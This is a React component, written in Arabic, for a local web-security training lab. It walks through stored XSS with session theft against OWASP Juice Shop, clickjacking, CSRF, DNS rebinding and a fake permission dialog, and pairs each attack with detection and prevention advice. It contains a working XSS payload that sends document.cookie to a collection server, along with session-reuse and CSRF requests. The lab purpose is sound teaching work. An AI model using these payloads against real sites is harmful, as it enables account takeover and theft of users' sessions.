"use client";

import { useState, type ReactNode } from "react";

type SessionRow = { id: string; createdAt: string; label: string };

type Demo = {
  key: string;
  title: string;
  target: string;
  steps: string[];
  commands?: string[];
  expected: string;
  detect: string;
  prevent: string;
  body?: ReactNode;
};

export default function AttacksDemo({ sessions }: { sessions: SessionRow[] }) {
  const [sessionId, setSessionId] = useState(sessions[0]?.id ?? "");
  const [note, setNote] = useState<Record<string, string>>({});
  const [saved, setSaved] = useState<Record<string, string>>({});
  const [frameProtected, setFrameProtected] = useState(false);
  const [frameOpacity, setFrameOpacity] = useState(0.2);
  const [fakeOpen, setFakeOpen] = useState(false);
  const [csrfOut, setCsrfOut] = useState("");

  async function log(demo: string) {
    const result = (note[demo] ?? "").trim();
    if (!result) {
      setSaved({ ...saved, [demo]: "اكتب النتيجة الأول" });
      return;
    }
    const res = await fetch("/api/attacks/log", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ demo, result, notes: result, sessionId: sessionId || undefined }),
    });
    const json = await res.json().catch(() => ({}));
    setSaved({
      ...saved,
      [demo]: res.ok ? `اتسجلت في تقرير الجلسة ✓` : `فشل: ${json.error ?? res.status}`,
    });
  }

  async function csrf(mode: "no_token" | "with_token" | "cookie_no_token") {
    if (mode === "cookie_no_token") {
      await fetch("/api/attacks/csrf-target", { credentials: "include" });
    }
    const res = await fetch("/api/attacks/csrf-target", {
      method: "POST",
      credentials: "include",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({
        action: "delete_account",
        mode,
        csrfToken: mode === "with_token" ? "wrong-token" : undefined,
      }),
    });
    const json = await res.json().catch(() => ({}));
    setCsrfOut(`${mode} → ${res.status} · ${JSON.stringify(json)}`);
  }

  const demos: Demo[] = [
    {
      key: "stored_xss",
      title: "١. Stored XSS ← سرقة جلسة ← استيلاء على الحساب",
      target: "OWASP Juice Shop على لابتوبك (127.0.0.1:3001) — هدف تدريبي مقصود",
      steps: [
        "شغّل المختبر: cd lab && docker compose up -d، وافتح http://127.0.0.1:3001",
        "سجّل دخول بحساب تدريبي، وروح لصفحة المنتج واكتب مراجعة (Review).",
        "اعترض طلب POST /api/Products/{id}/reviews في Burp، وغيّر حقل review بنص HTML فيه <script>.",
        "السيرفر بيخزّن النص زي ما هو (Stored XSS) — أي حد يفتح الصفحة بينفّذ السكربت.",
        "السكربت بيقرأ document.cookie (لأن كوكي الجلسة في Juice Shop مش HttpOnly في النسخ القديمة) وبيبعته لصفحة تجميع على جهازك.",
        "خد قيمة الكوكي، وافتح DevTools → Application → Cookies، وحطها مكان كوكي الجلسة، واعمل Refresh — الحساب بقى حسابك.",
      ],
      commands: [
        "# كوكي الجلسة في Juice Shop (اسمه token) — شاهده في DevTools → Application → Cookies",
        "# سكربت المراجعة (نص HTML، بيتخزن ويتنفّذ عند العرض):",
        "<img src=x onerror=\"fetch('http://127.0.0.1:9999/c?c='+document.cookie)\">",
        "# استقبال الكوكي محليًا (سيرفر تجميع تدريبي على لابتوبك):",
        "python3 -m http.server 9999",
        "# إعادة استخدام الجلسة (بعد ما تاخد قيمة token):",
        "curl -s -H \"Cookie: token=<value>\" http://127.0.0.1:3001/rest/user/whoami",
      ],
      expected:
        "Juice Shop بيخزّن المراجعة ويعرضها بدون تعقيم → السكربت بيتنفّذ. لو الكوكي HttpOnly، document.cookie بترجع فاضي ومفيش سرقة — ده الفرق بين هدف ضعيف وهدف محمي.",
      detect: "CSP مع report-uri + تعقيم المخرجات + فحص المدخلات + مراقبة طلبات لخارج الموقع من الصفحة.",
      prevent:
        "تشفير المخرجات حسب السياق + كوكي HttpOnly + SameSite + CSP صارمة + عدم استخدام innerHTML مع مدخلات المستخدم.",
      body: (
        <div className="mt-2 rounded-lg border border-white/10 bg-black/30 p-2.5 text-[10.5px] leading-relaxed text-slate-400">
          السلسلة كاملة بتتنفّذ محليًا على Juice Shop. الفرق اللي هتوثّقه: نسخة فيها الكوكي HttpOnly (مفيش سرقة)
          ونسخة من غيره (السرقة بتنجح).
        </div>
      ),
    },
    {
      key: "clickjacking",
      title: "٢. Clickjacking متسلسل — إطار شفاف فوق زرار مموّه",
      target: "/api/attacks/frame-target — نسخة غير محمية ونسخة محمية بنفس الكود",
      steps: [
        "خلّي الشفافية 0% عشان تشوف الزرار المموّه «اعرض التفاصيل» اللي المستخدم بيفتكره.",
        "رجّع الشفافية 25% — دلوقتي الإطار شفاف فوق الزرار، والضغطة بتروح للهدف.",
        "اضغط الزرار: الضغطة بتنفّذ إجراء الهدف (حذف حساب في المثال) مش الزرار المموّه.",
        "بدّل للهدف المحمي: المتصفح بيرفض يعرض الإطار لأن X-Frame-Options: DENY وframe-ancestors 'none'.",
        "في سلسلة كاملة: الضغطة الأولى بتحوّل لصفحة الهدف، والتانية بتنفّذ الإجراء — نفس الفكرة على خطوتين.",
      ],
      commands: [
        "curl -s -D- -o /dev/null \"http://127.0.0.1:3000/api/attacks/frame-target\"",
        "# ↑ مفيش ترويسات منع تأطير: الإطار هيتعرض",
        "curl -s -D- -o /dev/null \"http://127.0.0.1:3000/api/attacks/frame-target?protected=1\"",
        "# ↑ x-frame-options: DENY + content-security-policy: frame-ancestors 'none'",
      ],
      expected:
        "غير محمي: الإطار بيظهر والضغطة بتنفّذ إجراء الهدف. محمي: الإطار فاضي/مرفوض في المتصفح — نفس الصفحة، ترويسة واحدة فرقت.",
      detect: "CSP report-only + تحليل Referer للطلبات الحساسة + كشف التأطير من نطاقات غير متوقعة.",
      prevent: "X-Frame-Options: DENY + Content-Security-Policy: frame-ancestors 'self' + تأكيد للإجراءات الحساسة.",
      body: (
        <div className="mt-2">
          <div className="mb-2 flex flex-wrap items-center gap-2">
            <button
              onClick={() => setFrameProtected((v) => !v)}
              className="rounded-lg border border-cyan-400/40 bg-cyan-400/10 px-2.5 py-1 text-[11px] font-bold text-cyan-200"
            >
              {frameProtected ? "بدّل للهدف غير المحمي" : "بدّل للهدف المحمي (X-Frame-Options)"}
            </button>
            <span className="text-[10px] text-slate-500">الشفافية: {Math.round(frameOpacity * 100)}%</span>
            <input
              type="range"
              min={0}
              max={1}
              step={0.05}
              value={frameOpacity}
              onChange={(e) => setFrameOpacity(Number(e.target.value))}
              className="w-28"
            />
          </div>
          <div className="relative h-[260px] overflow-hidden rounded-xl border border-white/10 bg-black/40">
            <iframe
              key={String(frameProtected)}
              src={`/api/attacks/frame-target${frameProtected ? "?protected=1" : ""}`}
              title="هدف المختبر"
              style={{ opacity: frameOpacity }}
              className="h-full w-full"
            />
            <button
              onClick={() =>
                setNote({
                  ...note,
                  clickjacking: `ضغطة على الهدف ${frameProtected ? "المحمي (الإطار اتمنع)" : "غير المحمي (الإطار اتعرض)"}`,
                })
              }
              className="absolute bottom-3 left-1/2 -translate-x-1/2 rounded-lg bg-slate-700 px-4 py-2 text-[12px] font-bold text-white"
            >
              اعرض التفاصيل
            </button>
          </div>
          <p className="mt-1.5 text-[10px] text-slate-500">
            الزرار ده هو «الزرار المموّه». لو الإطار شفاف، المستخدم شايفه وهو فعليًا بيضغط على الهدف.
          </p>
        </div>
      ),
    },
    {
      key: "csrf",
      title: "٣. CSRF — طلب بيتنفّذ بجلسة الضحية",
      target: "/api/attacks/csrf-target — نسخة ضعيفة (كوكي بس) ونسخة محمية (token)",
      steps: [
        "اضغط «نفّذ بالكوكي (بدون token)»: الهدف بيحط كوكي جلسة تدريبي، وبعدها بيقبل الطلب بدون أي token.",
        "اضغط «نفّذ بـtoken غلط»: نفس الطلب اترفض بـ403 — الـtoken هو الفرق.",
        "افتح «صفحة المهاجم» وشوف الكود اللي موقع خارجي هيستخدمه.",
        "في الواقع: الضحية عنده كوكي الموقع، والصفحة الخبيثة بتبعت الطلب، والمتصفح بيبعت الكوكي تلقائيًا.",
      ],
      commands: [
        "# الطلب الضعيف (كوكي بس):",
        "curl -s -c /tmp/jar http://127.0.0.1:3000/api/attacks/csrf-target >/dev/null",
        "curl -s -b /tmp/jar -X POST http://127.0.0.1:3000/api/attacks/csrf-target \\",
        "  -H 'content-type: application/json' -d '{\"action\":\"delete_account\",\"mode\":\"cookie_no_token\"}'",
        "# النسخة المحمية (token):",
        "curl -s -X POST http://127.0.0.1:3000/api/attacks/csrf-target \\",
        "  -H 'content-type: application/json' -d '{\"action\":\"delete_account\",\"mode\":\"with_token\",\"csrfToken\":\"wrong\"}'",
      ],
      expected: "كوكي بدون token: 200 (اتنفّذ). token غلط: 403. الفرق سطر تحقق واحد على السيرفر.",
      detect: "مراقبة الطلبات بدون Origin/Referer مطابق + تحليل أنماط غير معتادة + SameSite cookies.",
      prevent: "CSRF token لكل طلب يغيّر حالة + SameSite=Lax/Strict + تحقق من Origin + تأكيد للإجراءات الحساسة.",
      body: (
        <div className="mt-2 flex flex-wrap items-center gap-2">
          <button
            onClick={() => csrf("cookie_no_token")}
            className="rounded-lg border border-rose-400/40 bg-rose-400/10 px-2.5 py-1 text-[11px] font-bold text-rose-200"
          >
            نفّذ بالكوكي (بدون token)
          </button>
          <button
            onClick={() => csrf("with_token")}
            className="rounded-lg border border-emerald-400/40 bg-emerald-400/10 px-2.5 py-1 text-[11px] font-bold text-emerald-200"
          >
            نفّذ بـtoken غلط
          </button>
          <a href="/api/attacks/csrf-target" target="_blank" className="text-[10.5px] text-cyan-300 underline">
            صفحة المهاجم
          </a>
          {csrfOut && (
            <code dir="ltr" className="block w-full overflow-x-auto rounded-md bg-black/50 px-2 py-1 text-left text-[10px] text-amber-200">
              {csrfOut}
            </code>
          )}
        </div>
      ),
    },
    {
      key: "dns_rebinding",
      title: "٤. DNS Rebinding — المتصفح يوصل لخدمة محلية بدون صلاحيات",
      target: "lab/dns-rebind + lab/cors-target (127.0.0.1:8081) — كله على لابتوبك",
      steps: [
        "الفكرة: نفس اسم النطاق يشاور أول مرة على عنوان المهاجم، وبعدين على 127.0.0.1 — المتصفح بيفتكر إنه نفس الأصل.",
        "شغّل المختبر: cd lab && docker compose up -d (هدف cors-target على 127.0.0.1:8081).",
        "شغّل سيرفر DNS التدريبي: python lab/dns-rebind/rebind_dns.py --first 127.0.0.2 --second 127.0.0.1",
        "غيّر DNS الكارت لـ127.0.0.1، وافتح http://rebind.test:8081/private، واعمل Refresh كذا مرة.",
        "الرد بيختلف بين كل محاولة لأن العنوان اللي النطاق بيشاور عليه بيتغيّر — ده جوهر الريبايند.",
      ],
      commands: [
        "cd lab && docker compose up -d",
        "python lab/dns-rebind/rebind_dns.py --first 127.0.0.2 --second 127.0.0.1",
        "# بعد تغيير DNS الكارت لـ127.0.0.1:",
        "curl -s -i -H 'Host: rebind.test' http://127.0.0.1:8081/private",
        "# الحماية: الخدمة ترفض Host خارجي، والمتصفح بيفرض Private Network Access",
      ],
      expected:
        "الخدمة المحلية بترد على الطلبات اللي جاية من أصل اتغيّر عنوانه. الحمايات الحديثة: DNS pinning، وPrivate Network Access، والتحقق من ترويسة Host.",
      detect: "تغيّر IP لنفس النطاق في سجلات DNS + طلبات داخلية بترويسة Host خارجية + تنبيه على ريبايند.",
      prevent: "التحقق من Host/Origin في الخدمات المحلية + PNA في Chromium + عزل الخدمات على loopback + تعطيل UPnP.",
      body: (
        <div className="mt-2 rounded-lg border border-white/10 bg-black/30 p-2.5 text-[10.5px] leading-relaxed text-slate-400">
          التمرين ده على لابتوبك بالكامل: سيرفر DNS تدريبي + هدف المختبر. مفيش دومين منشور ولا سيرفر خارجي.
          الخطوات الكاملة في <span className="font-mono text-slate-300">lab/dns-rebind/README.md</span>.
        </div>
      ),
    },
    {
      key: "ui_redressing",
      title: "٥. UI Redressing (إضافي) — نافذة صلاحية مزيفة",
      target: "صفحة الديمو نفسها (مفيش هدف خارجي)",
      steps: [
        "افتح النافذة المزيفة: شكلها زي نافذة صلاحية المتصفح.",
        "النص مكتوب فوقها إنها مزيفة — المستخدم العادي مش هيلاحظ الفرق.",
        "المتصفحات الحقيقية بترسم نافذة الصلاحية بره الصفحة، فالصفحة مش قادرة تقلدها.",
      ],
      expected:
        "نافذة مقنعة لكنها HTML بس — مفيش صلاحية بتتفتح. لو الصفحة طلبت صلاحية حقيقية، المتصفح بيرسم نافذته الخاصة فوق كل حاجة.",
      detect: "تعليم المستخدم + مؤشرات أصل واضحة + منع النوافذ المنبثقة + مراقبة تغيّر تخطيط صفحات الدخول.",
      prevent: "الاعتماد على browser chrome مش عناصر الصفحة + CSP + توعية + تأكيد مزدوج للإجراءات الحساسة.",
      body: (
        <div className="mt-2">
          <button
            onClick={() => setFakeOpen((v) => !v)}
            className="rounded-lg border border-amber-400/40 bg-amber-400/10 px-2.5 py-1 text-[11px] font-bold text-amber-200"
          >
            {fakeOpen ? "اقفل النافذة المزيفة" : "افتح النافذة المزيفة"}
          </button>
          {fakeOpen && (
            <div className="mt-2 rounded-xl border-2 border-rose-500/60 bg-[#202124] p-3 text-slate-100">
              <div className="mb-1 text-[9.5px] font-bold text-rose-300">مزيفة — مش نافذة متصفح حقيقية</div>
              <div className="text-[12px] font-bold">اسم الموقع عايز يستخدم الكاميرا والميكروفون</div>
              <div className="mt-1 text-[10.5px] text-slate-400">127.0.0.1 · web-to-device-lab.vercel.app</div>
              <div className="mt-3 flex justify-end gap-2">
                <button className="rounded-md bg-slate-700 px-3 py-1 text-[11px]">منع</button>
                <button className="rounded-md bg-[#8ab4f8] px-3 py-1 text-[11px] font-bold text-slate-900">سماح</button>
              </div>
            </div>
          )}
        </div>
      ),
    },
  ];

  return (
    <div className="space-y-3">
      <div className="card flex flex-wrap items-center gap-2 p-3">
        <span className="text-[11px] font-bold text-slate-400">الجلسة اللي هنسجل فيها:</span>
        <select
          value={sessionId}
          onChange={(e) => setSessionId(e.target.value)}
          className="rounded-lg border border-white/15 bg-black/40 px-2 py-1 text-[11px] text-slate-200"
        >
          {sessions.map((s) => (
            <option key={s.id} value={s.id}>
              {s.label} — {s.id.slice(0, 8)}
            </option>
          ))}
          {sessions.length === 0 && <option value="">مفيش جلسات — افتح الموقع الأول</option>}
        </select>
        <span className="text-[10px] text-slate-500">كل نتيجة بتتسجل كحدث في تقرير الجلسة (قسم محاولات الهجوم).</span>
      </div>

      {demos.map((d) => (
        <article key={d.key} className="card p-4">
          <h2 className="text-[13.5px] font-black text-slate-100">{d.title}</h2>
          <p className="mt-0.5 text-[10.5px] text-slate-500">
            الهدف: <span className="font-mono text-slate-400">{d.target}</span>
          </p>

          {d.body}

          <div className="mt-3 grid gap-2 lg:grid-cols-2">
            <div className="rounded-lg border border-white/10 bg-white/[0.02] p-2.5">
              <div className="text-[10px] font-bold text-slate-500">الخطوات</div>
              <ol className="mt-1 list-decimal space-y-0.5 pr-4 text-[11px] leading-relaxed text-slate-300">
                {d.steps.map((s) => (
                  <li key={s}>{s}</li>
                ))}
              </ol>
            </div>
            <div className="space-y-2">
              {d.commands && (
                <div className="rounded-lg border border-white/10 bg-black/30 p-2.5">
                  <div className="text-[10px] font-bold text-slate-500">الأمر / الطلب</div>
                  <pre dir="ltr" className="mt-1 overflow-x-auto text-left text-[10px] leading-relaxed text-cyan-200">
                    {d.commands.join("\n")}
                  </pre>
                </div>
              )}
              <div className="rounded-lg border border-sky-400/20 bg-sky-400/5 p-2.5">
                <div className="text-[10px] font-bold text-sky-300">النتيجة المتوقعة</div>
                <p className="mt-1 text-[11px] leading-relaxed text-slate-300">{d.expected}</p>
              </div>
              <div className="rounded-lg border border-emerald-400/20 bg-emerald-400/5 p-2.5">
                <div className="text-[10px] font-bold text-emerald-300">إزاي تتكشف / إزاي تمنع</div>
                <p className="mt-1 text-[11px] leading-relaxed text-slate-300">{d.detect}</p>
                <p className="mt-1 text-[11px] leading-relaxed text-slate-400">{d.prevent}</p>
              </div>
            </div>
          </div>

          <div className="mt-3 flex flex-wrap items-center gap-2">
            <input
              value={note[d.key] ?? ""}
              onChange={(e) => setNote({ ...note, [d.key]: e.target.value })}
              placeholder="اكتب النتيجة اللي شفتها (مثال: الإطار اتمنع — X-Frame-Options)"
              className="min-w-[220px] flex-1 rounded-lg border border-white/15 bg-black/40 px-2 py-1.5 text-[11px] text-slate-200"
            />
            <button
              onClick={() => log(d.key)}
              className="rounded-lg bg-cyan-500 px-3 py-1.5 text-[11px] font-bold text-slate-900 hover:bg-cyan-400"
            >
              سجّل النتيجة
            </button>
            {saved[d.key] && <span className="text-[10px] text-emerald-300">{saved[d.key]}</span>}
          </div>
        </article>
      ))}
    </div>
  );
}
